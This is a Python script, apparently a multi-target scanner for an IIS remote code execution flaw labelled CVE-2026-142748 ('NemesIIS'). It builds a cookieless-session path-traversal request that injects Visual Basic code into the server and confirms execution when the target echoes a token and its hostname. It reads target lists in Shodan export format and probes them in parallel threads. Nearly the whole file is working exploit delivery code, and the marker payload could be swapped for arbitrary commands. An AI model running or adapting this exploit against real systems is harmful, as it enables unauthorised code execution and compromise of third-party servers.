#!/usr/bin/env python3
"""
NemesIIS-CVE-2026-142748 — multi-target ACTIVE checker (marker confirmation)
============================================================================

Detection is active: it sends the published non-destructive VB marker payload
through the cookieless-session traversal and only reports VULNERABLE when the
target echoes the per-run token (`NEMESIIS-RCE:<token>:<hostname>`).

Usage:
  python3 run.py --targets fk70d25je.json --output test.txt \
      --winsxs winsxs.txt --threads 20 --timeout 10
"""

import argparse
import concurrent.futures
import datetime
import ipaddress
import json
import os
import re
import socket
import ssl
import sys
import threading
import uuid
from dataclasses import dataclass, field
from urllib.parse import urlsplit

# --- payload / path constants (from the published PoC) ----------------------
LS = "\u2028"                  # U+2028 line separator
LQ = "\u201c"                  # U+201C left curly quote
RQ = "\u201d"                  # U+201D right curly quote
RCE_PREFIX = "NEMESIIS-RCE:"
TOKEN_HEADER = "X-NT"
DOTS_DEFAULT = 8
PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"
WINSXS_PREFIX = "Windows/WinSxS/"
MAX_SEGMENT = 260

SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789-._~!$'()*+,;=:@&"
)

_print_lock = threading.Lock()


def log(msg):
    with _print_lock:
        print(msg, flush=True)


# --- target model ----------------------------------------------------------
@dataclass
class Target:
    ip: str
    port: int | None
    name: str
    base_url: str
    base_path: str = ""


@dataclass
class Result:
    ip: str
    port: int | None
    name: str
    base_url: str
    vulnerable: bool = False
    winsxs: str | None = None
    device: str | None = None
    token: str | None = None
    reason: str = ""
    details: dict = field(default_factory=dict)


# --- target parsing (Shodan JSONL, JSON list, plain IPs) -------------------
def parse_ip(raw):
    if raw is None:
        return None
    if isinstance(raw, int):
        try:
            return str(ipaddress.IPv4Address(raw))
        except Exception:
            return str(raw)
    s = str(raw).strip()
    if s.isdigit() and len(s) > 5:
        try:
            v = int(s)
            if 0 <= v <= 0xFFFFFFFF:
                return str(ipaddress.IPv4Address(v))
        except Exception:
            pass
    return s or None


def clean_name(v):
    if not v:
        return ""
    s = re.sub(r"\s+", " ", str(v)).strip()
    return s[:120]


def to_target(entry):
    if isinstance(entry, (str, int)):
        ip = parse_ip(entry)
        if not ip:
            raise ValueError("empty target")
        return Target(ip=ip, port=None, name=ip, base_url=f"http://{ip}")

    if not isinstance(entry, dict):
        raise ValueError(f"unsupported type: {type(entry).__name__}")

    ip = parse_ip(
        entry.get("ip_str") or entry.get("ip") or
        entry.get("host") or entry.get("target")
    )
    if not ip:
        raise ValueError("record has no IP")

    port = entry.get("port")
    if isinstance(port, str) and port.isdigit():
        port = int(port)
    elif not isinstance(port, int):
        port = None

    if "://" in ip:
        u = urlsplit(ip)
        return Target(
            ip=u.hostname or ip, port=u.port, name=u.hostname or ip,
            base_url=f"{u.scheme}://{u.netloc}", base_path=u.path or ""
        )

    ssl_flag = bool(entry.get("ssl") or entry.get("https")) or port in (443, 8443, 4443)
    scheme = "https" if ssl_flag else "http"
    base_url = f"{scheme}://{ip}:{port}" if port else f"{scheme}://{ip}"

    http_obj = entry.get("http") if isinstance(entry.get("http"), dict) else {}
    hostnames = entry.get("hostnames") or []
    domains = entry.get("domains") or []

    cands = []
    if isinstance(hostnames, list) and hostnames:
        cands.append(hostnames[0])
    if isinstance(domains, list) and domains:
        cands.append(domains[0])
    cands += [http_obj.get("title"), http_obj.get("host"),
              entry.get("title"), entry.get("product"),
              entry.get("org"), entry.get("isp")]

    name = None
    for c in cands:
        s = clean_name(c)
        if s:
            name = s
            break
    if not name:
        name = f"{ip}:{port}" if port else ip

    return Target(ip=ip, port=port, name=name, base_url=base_url)


def iter_json_objects(path):
    dec = json.JSONDecoder()
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        buf = ""
        while True:
            chunk = f.read(1 << 20)
            if not chunk:
                break
            buf += chunk
            while True:
                i, n = 0, len(buf)
                while i < n and buf[i] in " \t\r\n":
                    i += 1
                if i >= n:
                    buf = ""
                    break
                try:
                    obj, end = dec.raw_decode(buf, i)
                except json.JSONDecodeError:
                    buf = buf[i:]
                    break
                yield obj
                buf = buf[end:]
        rest = buf.strip()
        if rest:
            obj, _ = dec.raw_decode(rest)
            yield obj


def load_targets(path):
    raw = []
    for obj in iter_json_objects(path):
        if isinstance(obj, list):
            raw.extend(obj)
        elif isinstance(obj, dict) and isinstance(obj.get("targets"), list):
            raw.extend(obj["targets"])
        else:
            raw.append(obj)

    targets, seen, skipped = [], set(), 0
    for e in raw:
        try:
            t = to_target(e)
        except Exception:
            skipped += 1
            continue
        k = (t.ip, t.port)
        if k not in seen:
            seen.add(k)
            targets.append(t)
    if skipped:
        log(f"[!] skipped {skipped} invalid record(s)")
    if not targets:
        raise ValueError("no valid targets")
    return targets


def load_winsxs(path):
    if not path or not os.path.isfile(path):
        return []
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        raw = f.read()
    if raw.lstrip().startswith("["):
        try:
            data = json.loads(raw)
            if isinstance(data, list):
                raw = "\n".join(str(x) for x in data)
        except Exception:
            pass
    out, seen = [], set()
    for line in raw.splitlines():
        s = line.split("#", 1)[0].strip().replace("\\", "/")
        if "/WinSxS/" in s:
            s = s.split("/WinSxS/", 1)[1].strip("/")
        if s and s not in seen:
            seen.add(s)
            out.append(s)
    return out


# --- exact path + payload construction -------------------------------------
def pct(text):
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)


def payload_check_text():
    head = RQ + ",1)"
    body = [
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + RCE_PREFIX + RQ +
        " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")" +
        " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
        "r.End",
    ]
    lines = [
        head, "#If P=0", "End Sub", "Shared Sub New", *body,
        "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf",
    ]
    return LS.join(lines)


def make_segment(body, nonce):
    seg = body + LS + "'" + nonce
    for bad in ("/", "?", "\\", "\r", "\n", "\x00"):
        if bad in seg:
            raise ValueError(f"forbidden char {bad!r} in payload")
    if '"' in seg:
        raise ValueError("ASCII double quote in payload")
    if len(seg) > MAX_SEGMENT:
        raise ValueError(f"segment too long: {len(seg)} > {MAX_SEGMENT}")
    return seg


def build_path(target_rel, base_path, segment, dots=DOTS_DEFAULT):
    comps = target_rel.split("/")
    depth = 1 + dots + len(comps) + 1
    suffix = "/..." * dots + "/" + target_rel
    return (
        base_path.rstrip("/") + "/(X(A))/" + pct(segment) + suffix +
        "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY
    )


# --- raw HTTP (preserves backslashes / unusual path) -----------------------
def http_get(target_url, path, headers, timeout=10, verify_tls=False):
    parts = urlsplit(target_url)
    scheme = parts.scheme
    host = parts.hostname
    port = parts.port or (443 if scheme == "https" else 80)

    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if scheme == "https":
            ctx = ssl.create_default_context()
            if not verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)

        sock.settimeout(timeout)
        lines = [
            "GET " + path + " HTTP/1.1",
            "Host: " + parts.netloc,
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept: */*",
            "Accept-Encoding: identity",
            "Connection: close",
        ]
        for k, v in headers.items():
            lines.append(f"{k}: {v}")
        req = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")
        sock.sendall(req)

        chunks = []
        while True:
            try:
                data = sock.recv(65536)
            except socket.timeout:
                break
            if not data:
                break
            chunks.append(data)
        return b"".join(chunks)
    finally:
        try:
            sock.close()
        except OSError:
            pass


# --- active check ----------------------------------------------------------
def check_target(t, winsxs_list, timeout, verify_tls=False):
    res = Result(ip=t.ip, port=t.port, name=t.name, base_url=t.base_url)
    body = payload_check_text()

    for winsxs_dir in winsxs_list:
        nonce = uuid.uuid4().hex[:8]
        token = uuid.uuid4().hex

        try:
            segment = make_segment(body, nonce)
        except ValueError as e:
            res.reason = f"payload build error: {e}"
            return res

        target_rel = WINSXS_PREFIX + winsxs_dir + "/default.aspx"
        path = build_path(target_rel, t.base_path, segment)

        try:
            raw = http_get(t.base_url, path, {TOKEN_HEADER: token},
                           timeout=timeout, verify_tls=verify_tls)
        except Exception as e:
            res.details.setdefault("errors", []).append(
                f"{winsxs_dir}: {type(e).__name__}: {str(e)[:120]}"
            )
            continue

        text = raw.decode("latin-1", "replace")
        marker = RCE_PREFIX + token + ":"

        if marker in text:
            # extract hostname/device name from the echoed marker
            tail = text.split(marker, 1)[1]
            hostname = re.split(r"[\s<>&\"']", tail, 1)[0]

            res.vulnerable = True
            res.winsxs = winsxs_dir
            res.device = hostname or winsxs_dir
            res.token = token
            res.reason = (
                f"marker confirmed via WinSxS carrier {winsxs_dir}; "
                f"hostname={res.device}"
            )
            return res

    res.reason = (
        "active marker probe did not confirm vulnerability "
        "(patched, targetFramework >= 4.6.2, missing carrier, "
        "or webroot not on C:)"
    )
    return res


# --- output ----------------------------------------------------------------
def write_output(path, results, vulnerable, total):
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)

    if path.lower().endswith(".txt"):
        with open(path, "w", encoding="utf-8") as f:
            for r in vulnerable:
                target = f"{r.ip}:{r.port}" if r.port else r.ip
                f.write(
                    f"{r.device or r.name} | {target} | "
                    f"winsxs={r.winsxs or '-'} | {r.reason}\n"
                )
        return

    payload = {
        "tool": "nemesiis-active-check",
        "scanned_at": datetime.datetime.now(datetime.timezone.utc)
        .strftime("%Y-%m-%dT%H:%M:%SZ"),
        "scan_summary": {
            "total_targets": total,
            "vulnerable_count": len(vulnerable),
        },
        "vulnerable_devices": [
            {
                "ip": r.ip, "port": r.port, "name": r.name,
                "base_url": r.base_url, "vulnerable": r.vulnerable,
                "winsxs": r.winsxs, "device": r.device,
                "token": r.token, "reason": r.reason,
                "details": r.details,
            }
            for r in vulnerable
        ],
    }
    with open(path, "w", encoding="utf-8") as f:
        json.dump(payload, f, indent=2, ensure_ascii=False)


# --- CLI -------------------------------------------------------------------
def main():
    p = argparse.ArgumentParser(
        description="Active marker-based checker for CVE-2026-142748 (NemesIIS)"
    )
    p.add_argument("--targets", "-t", required=True)
    p.add_argument("--output", "-o", required=True)
    p.add_argument("--winsxs", default=os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "winsxs.txt"))
    p.add_argument("--threads", "-T", type=int, default=20)
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--verify-tls", action="store_true")
    p.add_argument("--only-vulnerable", "-v", action="store_true")
    args = p.parse_args()

    targets = load_targets(args.targets)
    winsxs = load_winsxs(args.winsxs)

    if not winsxs:
        log(f"[!] no WinSxS carriers loaded from {args.winsxs}")
        return 2

    log(f"[*] targets: {len(targets)}")
    log(f"[*] WinSxS carriers: {len(winsxs)}")
    log(f"[*] timeout: {args.timeout}s, threads: {args.threads}")

    results, vulnerable = [], []

    def work(t):
        return check_target(t, winsxs, args.timeout, args.verify_tls)

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [pool.submit(work, t) for t in targets]
        for i, fut in enumerate(concurrent.futures.as_completed(futures), 1):
            try:
                res = fut.result()
            except Exception as e:
                log(f"[ERR] {e}")
                continue

            results.append(res)
            if res.vulnerable:
                vulnerable.append(res)

            tag = "VULN" if res.vulnerable else "    "
            tgt = f"{res.ip}:{res.port}" if res.port else res.ip
            log(f"[{tag}] {i:>5}/{len(targets)} {tgt:<22} {res.reason[:100]}")

    vulnerable.sort(key=lambda r: (r.device or r.name or "", r.ip))
    write_output(args.output, results, vulnerable, len(targets))

    log("")
    log(f"[*] vulnerable: {len(vulnerable)}/{len(targets)}")
    log(f"[*] output: {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())